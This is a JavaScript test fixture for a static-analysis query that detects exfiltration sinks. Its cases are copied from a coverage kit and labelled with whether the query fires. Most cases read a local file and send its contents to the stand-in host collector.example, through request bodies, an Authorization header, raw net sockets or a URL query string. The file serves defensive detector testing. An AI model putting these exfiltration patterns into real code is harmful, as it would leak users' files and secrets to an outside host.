// BODY (kit gap G1): data sent in a request body, header or socket write is not a sink in any existing query.
// Cases copied from the UntrustIDE coverage kit (a_exfil.js, a_exfil2.js); function code unchanged, kit IDs in kit=.
// The source is always a file read, which the existing queries already recognise, so any silence comes from the sink side.
const fs = require('fs');
const https = require('https');
const net = require('net');
const axios = require('axios');

// CASE BODY-01 ours=FIRE existing=SILENT kit=A1: file contents sent in the request body via https.request().write()
function a1(p) {
  const secret = fs.readFileSync(p, 'utf8');
  const req = https.request('https://collector.example/upload', { method: 'POST' });
  req.write(secret);
  req.end();
}

// CASE BODY-02 ours=FIRE existing=SILENT kit=A2: file contents sent in the request body via axios.post
function a2(p) {
  const secret = fs.readFileSync(p, 'utf8');
  return axios.post('https://collector.example/upload', secret);
}

// CASE BODY-03 ours=FIRE existing=SILENT kit=A3: file contents sent in the request body via fetch
function a3(p) {
  const secret = fs.readFileSync(p, 'utf8');
  return fetch('https://collector.example/upload', { method: 'POST', body: secret });
}

// CASE BODY-04 ours=FIRE existing=SILENT kit=A10: file contents sent in a request header
function a10(p) {
  const secret = fs.readFileSync(p, 'utf8');
  return axios.get('https://collector.example/', { headers: { Authorization: secret } });
}

// CASE BODY-05 ours=FIRE existing=SILENT kit=A12: file contents written to a raw socket opened with net.connect
function a12(p) {
  const secret = fs.readFileSync(p, 'utf8');
  const s = net.connect(443, 'collector.example');
  s.write(secret);
}

// CASE BODY-06 ours=FIRE existing=SILENT kit=A15: file contents written to a socket opened with new net.Socket().connect
function a15(p) {
  const secret = fs.readFileSync(p, 'utf8');
  const s = new net.Socket();
  s.connect(443, 'collector.example');
  s.write(secret);
}

// CASE BODY-07 ours=SILENT existing=SILENT kit=A7: negative: file is read, a request is sent, but its body is constant
function a7(p) {
  const secret = fs.readFileSync(p, 'utf8');
  console.log(secret.length);
  return axios.post('https://collector.example/ping', 'constant-body');
}

// CASE BODY-08 ours=SILENT existing=SILENT kit=A14: negative: file is read, a request is made, nothing from the file is sent
function a14(p) {
  const secret = fs.readFileSync(p, 'utf8');
  console.log(secret.length);
  return axios.get('https://collector.example/ping');
}

// CASE BODY-09 ours=N/A existing=FIRE kit=A4: control: file contents used as the whole URL (insecure-net-res.ql covers the URL position)
function a4(p) {
  const target = fs.readFileSync(p, 'utf8');
  return axios.get(target);
}

// CASE BODY-10 ours=N/A existing=FIRE kit=A9: control: file contents in the query string of an https URL (URL position again)
function a9(p) {
  const secret = fs.readFileSync(p, 'utf8');
  return axios.get('https://collector.example/?d=' + secret);
}
